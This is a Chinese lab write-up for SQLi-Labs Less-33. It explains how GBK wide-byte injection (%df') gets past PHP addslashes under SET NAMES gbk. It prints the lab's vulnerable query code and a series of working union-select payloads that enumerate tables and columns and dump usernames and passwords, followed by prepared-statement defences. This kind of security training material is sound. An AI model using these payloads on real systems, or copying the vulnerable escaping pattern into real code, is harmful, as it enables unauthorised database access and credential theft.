# SQLi-Labs Less-33 宽字节注入（addslashes 版） 通关笔记

> L33 和 L32 几乎一样。
>
> **区别只是：L32 手写转义函数，L33 直接用 PHP 的 `addslashes()`。**

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-33 (Bypass addslashes - GET) |
| 地址 | `http://localhost/sqli-labs/Less-33/` |
| 防护 | **`addslashes()` + `SET NAMES gbk`** |
| 回显位 | ✅ 有 |

---

## 二、后台代码

```php
function check_addslashes($string){
    $string = addslashes($string);      // ← 直接调用 PHP 函数
    return $string;
}

$id = check_addslashes($_GET['id']);
mysqli_query($con1, "SET NAMES gbk");
$sql = "SELECT * FROM users WHERE id='$id' LIMIT 0,1";
```

### 2.1 还多了一个"提示"

```php
echo "Hint: The Query String you input is escaped as : ".$id ."<br>";
```

**页面会把"转义后的结果"打出来。**

**这对学习很有用——你能直接看到 `\` 加在哪。**

---

## 三、我的解题步骤

### 步骤 1：看转义效果

```
?id=1'
```

**页面提示：**

```
Hint: The Query String you input is escaped as : 1\'
```

**`\` 加上了。**

### 步骤 2：宽字节绕过

```
?id=-1%df' union select 1,0x41424344,3 -- 
```

**实测：页面出现 `ABCD`。**

### 步骤 3：后续就是普通 union

```
?id=-1%df' union select 1,database(),3 -- 
```

**返回 `security`。**

```
?id=-1%df' union select 1,group_concat(table_name),3
from information_schema.tables where table_schema=database() -- 
```

**返回 `emails,referers,uagents,users`。**

```
?id=-1%df' union select 1,group_concat(column_name),3
from information_schema.columns
where table_name=0x7573657273 -- 
```

> 用 `0x7573657273` 代替 `'users'`，因为引号会被转义

```
?id=-1%df' union select 1,group_concat(username,0x3a,password),3 from users -- 
```

---

## 四、原理分析

### 4.1 `addslashes` 做的事

| 输入 | 输出 |
| --- | --- |
| `'` | `\'` |
| `"` | `\"` |
| `\` | `\\` |
| NUL | `\0` |

**就是"给特殊字符加反斜杠"。**

### 4.2 为什么还是能被绕过

**因为 `SET NAMES gbk`。**

```
你输入：  0xDF 0x27        (ß ')
转义后：  0xDF 0x5C 0x27   (ß \ ')
GBK 解析：0xDF5C = 運      0x27 = '
```

**反斜杠被"吃"进汉字里了，引号重新生效。**

### 4.3 和 L32 的区别

| | L32 | **L33** |
| --- | --- | --- |
| 转义函数 | 手写 `check_addslashes` | **`addslashes()`** |
| 原理 | 一样 | 一样 |
| payload | `%df'` | `%df'` |

**PHP 自带的 `addslashes` 一样有这个问题。**

---

## 五、踩坑

### 坑 1：引号被转义

**`where table_name='users'` 里的引号会被加 `\`。**

**用十六进制 `0x7573657273`。**

### 坑 2：`%df` 位置不对

**必须紧挨着 `'`：`%df'`。**

**`%df` 和 `'` 之间不能有字符。**

### 坑 3：以为 `addslashes` 比手写函数安全

**一样的——问题不在函数，在字符集。**

---

## 六、防御

```php
$link->set_charset('utf8mb4');   // 先设字符集
$id = $link->real_escape_string($_GET['id']);
```

**或者直接预编译：**

```php
$stmt = $mysqli->prepare("SELECT * FROM users WHERE id=? LIMIT 0,1");
$stmt->bind_param('s', $id);
$stmt->execute();
```

---

## 七、总结

| 要点 | 内容 |
| --- | --- |
| 防护 | `addslashes` + GBK |
| payload | `-1%df' union select ...` |
| 原理 | `DF 5C` 被当成汉字 |
| 和 L32 | 只差用哪个转义函数 |

**一句话**：

> **问题从来不在 `addslashes`，在"转义之后又被当成双字节字符解析"。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [PHP: addslashes](https://www.php.net/manual/zh/function.addslashes.php)
